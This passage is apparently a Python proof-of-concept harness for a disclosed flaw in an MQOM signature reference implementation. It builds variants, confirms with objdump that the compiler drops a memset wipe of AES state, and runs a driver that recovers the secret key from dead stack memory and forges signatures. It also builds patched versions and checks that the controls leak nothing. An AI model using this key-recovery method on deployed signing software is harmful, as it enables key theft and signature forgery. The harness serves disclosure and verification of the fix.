        "    }\\\n"
        "} while(0);"
    )
    if txt.count(old_tail) != 2:
        fail("rijndael_ct64_enc.h tail anchor count != 2")
    parts = txt.split(old_tail)
    prefix = old_tail.removesuffix("} while(0);")
    tail_1 = (
        prefix
        + "    rijndael_cleanse(comp_skey, sizeof(comp_skey));\\\n"
        + "    rijndael_cleanse(q, sizeof(q));\\\n"
        + "    rijndael_cleanse(w, sizeof(w));\\\n"
        + "    rijndael_cleanse(w_tmp, sizeof(w_tmp));\\\n"
        + "} while(0);"
    )
    tail_2 = (
        prefix
        + "    rijndael_cleanse(q, sizeof(q));\\\n"
        + "    rijndael_cleanse(w, sizeof(w));\\\n"
        + "    rijndael_cleanse(w_tmp, sizeof(w_tmp));\\\n"
        + "} while(0);"
    )
    p.write_text(parts[0] + tail_1 + parts[1] + tail_2 + parts[2])


def apply_ref_fix(work_dir: Path) -> None:
    p = work_dir / "rijndael/rijndael_ref.c"
    txt = p.read_text()
    if "memset(state, 0, sizeof(state));" not in txt:
        fail("rijndael_ref.c missing memset(state, ...)")
    txt = txt.replace("memset(state, 0, sizeof(state));", "rijndael_cleanse(state, sizeof(state));")
    p.write_text(txt)


def link_driver(work_dir: Path) -> Path:
    objs = sorted(
        str(p)
        for p in work_dir.rglob("*.o")
        if not p.is_relative_to(work_dir / "sha3")
    )
    exe = work_dir / "driver_19"
    lres = subprocess.run(
        ["gcc", "-O3", *objs, str(work_dir / "sha3/libhash.a"), "-lpthread", "-o", str(exe)],
        cwd=work_dir,
        capture_output=True,
        text=True,
    )
    if lres.returncode != 0:
        fail(f"link {work_dir.name} failed:\n{lres.stderr}")
    return exe


def build_target(src_dir: Path, work_dir: Path, extra_flags: tuple[str, ...]) -> Path:
    shutil.copytree(src_dir, work_dir)
    (work_dir / "driver_19.c").write_text(DRIVER_C)
    cmd = [
        "make",
        "-j4",
        "CC=gcc",
        "FORCE_PLATFORM_REF=1",
        "USE_ENC_CTX_CLEANSING=1",
        *extra_flags,
        "EXTRA_SRC=driver_19.c",
        "all",
    ]
    res = subprocess.run(cmd, cwd=work_dir, capture_output=True, text=True)
    if res.returncode != 0:
        fail(f"build {work_dir.name} failed:\n{res.stdout}\n{res.stderr}")
    return link_driver(work_dir)


def build_repaired_from_base(base_dir: Path, work_dir: Path, extra_flags: tuple[str, ...], fix_kind: str) -> Path:
    shutil.copytree(base_dir, work_dir)
    if fix_kind == "ct64":
        apply_ct64_fix(work_dir)
        stale_obj = work_dir / "rijndael/rijndael_ct64.o"
    elif fix_kind == "ref":
        apply_ref_fix(work_dir)
        stale_obj = work_dir / "rijndael/rijndael_ref.o"
    else:
        fail(f"unknown fix_kind {fix_kind}")
    if stale_obj.exists():
        stale_obj.unlink()
    cmd = [
        "make",
        "-j4",
        "CC=gcc",
        "FORCE_PLATFORM_REF=1",
        "USE_ENC_CTX_CLEANSING=1",
        *extra_flags,
        "EXTRA_SRC=driver_19.c",
        str(stale_obj.relative_to(work_dir)),
    ]
    res = subprocess.run(cmd, cwd=work_dir, capture_output=True, text=True)
    if res.returncode != 0:
        fail(f"incremental repaired build {work_dir.name} failed:\n{res.stdout}\n{res.stderr}")
    return link_driver(work_dir)


def check_ref_objdump(obj_path: Path, expect_cleanse: bool) -> None:
    dis = subprocess.run(["objdump", "-dr", str(obj_path)], check=True, capture_output=True, text=True).stdout
    rel = subprocess.run(["objdump", "-r", str(obj_path)], check=True, capture_output=True, text=True).stdout
    if expect_cleanse and "memset" not in rel:
        fail(f"{obj_path}: repaired rijndael_ref.o missing memset relocation for rijndael_memset_ptr")
    if not expect_cleanse and "memset" in rel:
        fail(f"{obj_path}: unmodified rijndael_ref.o unexpectedly retained memset relocation")
    for fn in ("aes128_ref_enc", "aes256_ref_enc", "rijndael256_ref_enc"):
        marker = f"<{fn}>:"
        idx = dis.find(marker)
        if idx < 0:
            fail(f"{obj_path}: missing symbol {fn}")
        end = dis.find("\n\n", idx)
        body = dis[idx:] if end < 0 else dis[idx:end]
        has_wipe = ("memset" in body) or ("rijndael_memset_ptr" in body) or (".data.rel" in body and "call" in body)
        if expect_cleanse and not has_wipe:
            fail(f"{fn} in repaired rijndael_ref.o missing indirect rijndael_memset_ptr wipe call")
        if not expect_cleanse and has_wipe:
            fail(f"{fn} in unmodified rijndael_ref.o unexpectedly retained memset wipe")


def run_json(exe: Path, *args: str) -> dict[str, int]:
    res = subprocess.run([str(exe), *args], cwd=exe.parent, capture_output=True, text=True)
    if res.returncode != 0:
        fail(f"{exe.parent.name} {args} failed (rc={res.returncode}): {res.stdout} {res.stderr}")
    return json.loads(res.stdout.strip())


def main() -> None:
    t0 = time.monotonic()
    verify_pinned_sources()
    check_host_prereqs()
    print(f"[1/4] 36-directory SHA-256 source/Makefile pin and source audit: PASS ({time.monotonic() - t0:.2f}s)")

    with tempfile.TemporaryDirectory(prefix="mqom19_") as tmp:
        tmp_p = Path(tmp)
        src_ct = C_REF / "mqom3_cat1_gf16_fast_ct"
        src_ot = C_REF / "mqom3_cat1_gf16_fast_ot"

        base_specs = {
            "ct_memopt": (src_ct, tmp_p / "ct_memopt", ("SIGN_MEMOPT=1", "USE_PIOP_CACHE=0")),
            "ct_nokeep": (src_ct, tmp_p / "ct_nokeep", ("BLC_DEFAULT_NO_KEEP_TREES=1",)),
            "ct_default": (src_ct, tmp_p / "ct_default", ()),
            "ot_memopt": (src_ot, tmp_p / "ot_memopt", ("SIGN_MEMOPT=1", "USE_PIOP_CACHE=0")),
            "ot_nokeep": (src_ot, tmp_p / "ot_nokeep", ("BLC_DEFAULT_NO_KEEP_TREES=1",)),
            "ot_default": (src_ot, tmp_p / "ot_default", ()),
            "ct_ref_dse": (src_ct, tmp_p / "ct_ref_dse", ("RIJNDAEL_CONSTANT_TIME_REF=1",)),
        }

        t_b = time.monotonic()
        with ThreadPoolExecutor(max_workers=7) as pool:
            futs = {
                name: pool.submit(build_target, sdir, wdir, flags)
                for name, (sdir, wdir, flags) in base_specs.items()
            }
            exes = {name: fut.result() for name, fut in futs.items()}

        rep_specs = {
            "ct_memopt_rep": (tmp_p / "ct_memopt", tmp_p / "ct_memopt_rep", ("SIGN_MEMOPT=1", "USE_PIOP_CACHE=0"), "ct64"),
            "ot_memopt_rep": (tmp_p / "ot_memopt", tmp_p / "ot_memopt_rep", ("SIGN_MEMOPT=1", "USE_PIOP_CACHE=0"), "ct64"),
            "ct_ref_rep": (tmp_p / "ct_ref_dse", tmp_p / "ct_ref_rep", ("RIJNDAEL_CONSTANT_TIME_REF=1",), "ref"),
        }
        with ThreadPoolExecutor(max_workers=3) as pool:
            rfuts = {
                name: pool.submit(build_repaired_from_base, bdir, wdir, flags, fix)
                for name, (bdir, wdir, flags, fix) in rep_specs.items()
            }
            for name, fut in rfuts.items():
                exes[name] = fut.result()
        print(f"[2/4] Built 10 clean/repaired CT & OT targets (USE_ENC_CTX_CLEANSING=1): PASS ({time.monotonic() - t_b:.2f}s)")

        # Mandatory objdump -dr DSE check on rijndael_ref.o
        check_ref_objdump(tmp_p / "ct_ref_dse/rijndael/rijndael_ref.o", expect_cleanse=False)
        check_ref_objdump(tmp_p / "ct_ref_rep/rijndael/rijndael_ref.o", expect_cleanse=True)
        print("[3/4] objdump -dr confirms the tested host GCC -O3 eliminates memset(state) in rijndael_ref.c and retains rijndael_cleanse: PASS")

        # Live blind dead-stack key-recovery and fresh-message forgery witnesses
        for label, exe_name, mode in (
            ("CT RIJNDAEL_BITSLICE SIGN_MEMOPT=1", "ct_memopt", "1"),
            ("CT RIJNDAEL_BITSLICE BLC_DEFAULT_NO_KEEP_TREES=1", "ct_nokeep", "1"),
            ("CT RIJNDAEL_BITSLICE crypto_sign_finalize", "ct_default", "2"),
            ("OT RIJNDAEL_BITSLICE SIGN_MEMOPT=1", "ot_memopt", "1"),
            ("OT RIJNDAEL_BITSLICE BLC_DEFAULT_NO_KEEP_TREES=1", "ot_nokeep", "1"),
            ("OT RIJNDAEL_BITSLICE crypto_sign_finalize", "ot_default", "2"),
        ):
            out = run_json(exes[exe_name], mode)
            if out["ts0_hits"] < 1 or out["ts1_hits"] < 1 or out["sk_exact"] != 1 or out["forge_ok"] != 1:
                fail(f"{label} expected full blind key recovery & forgery, got {out}")

        # RIJNDAEL_CONSTANT_TIME_REF=1 DSE live witness (prepare with ct_default, finalize with ct_ref_dse, verify forgery with ct_default)
        prep_file = tmp_p / "ref_prep.bin"
        rec_file = tmp_p / "ref_rec.bin"
        subprocess.run([str(exes["ct_default"]), "prep_file", str(prep_file)], check=True)
        out_ref = run_json(exes["ct_ref_dse"], "2", str(prep_file), str(rec_file))
        if out_ref["ts1_hits"] < 1 or out_ref["sk_exact"] != 1:
            fail(f"RIJNDAEL_CONSTANT_TIME_REF=1 DSE expected ts1_hits>=1 & sk_exact==1, got {out_ref}")
        f_chk = subprocess.run([str(exes["ct_default"]), "forge_check", str(rec_file)], capture_output=True, text=True)
        if f_chk.returncode != 0:
            fail("RIJNDAEL_CONSTANT_TIME_REF=1 forged signature failed unmodified crypto_sign_open")

        # Negative and repaired controls
        out_prefill = run_json(exes["ct_memopt"], "0")
        if any(out_prefill[k] != 0 for k in ("ts0_hits", "ts1_hits", "sk_exact", "forge_ok")):
            fail(f"prefill-only negative control unexpectedly matched: {out_prefill}")

        out_keep = run_json(exes["ct_default"], "1")
        if any(out_keep[k] != 0 for k in ("ts0_hits", "ts1_hits", "sk_exact", "forge_ok")):
            fail(f"default BLC_KEEP_ALL_TREES_IN_MEMORY control unexpectedly matched e=tau-1: {out_keep}")

        for label, exe_name in (
            ("CT ct64 repaired", "ct_memopt_rep"),
            ("OT ct64 repaired", "ot_memopt_rep"),
        ):
            out_rep = run_json(exes[exe_name], "1")
            if any(out_rep[k] != 0 for k in ("ts0_hits", "ts1_hits", "sk_exact", "forge_ok")):
                fail(f"{label} control leaked residue: {out_rep}")

        out_ref_rep = run_json(exes["ct_ref_rep"], "2", str(prep_file))
        if any(out_ref_rep[k] != 0 for k in ("ts0_hits", "ts1_hits", "sk_exact", "forge_ok")):
            fail(f"CT rijndael_ref repaired control leaked residue: {out_ref_rep}")

        print("[4/4] All 7 tested Category-1 CT/OT blind dead-stack 100% sk recoveries + fresh-message forgeries and all 5 controls: PASS")

    print(f"PASS [{CANDIDATE}] all checks passed in {time.monotonic() - t0:.2f}s")


if __name__ == "__main__":
    main()
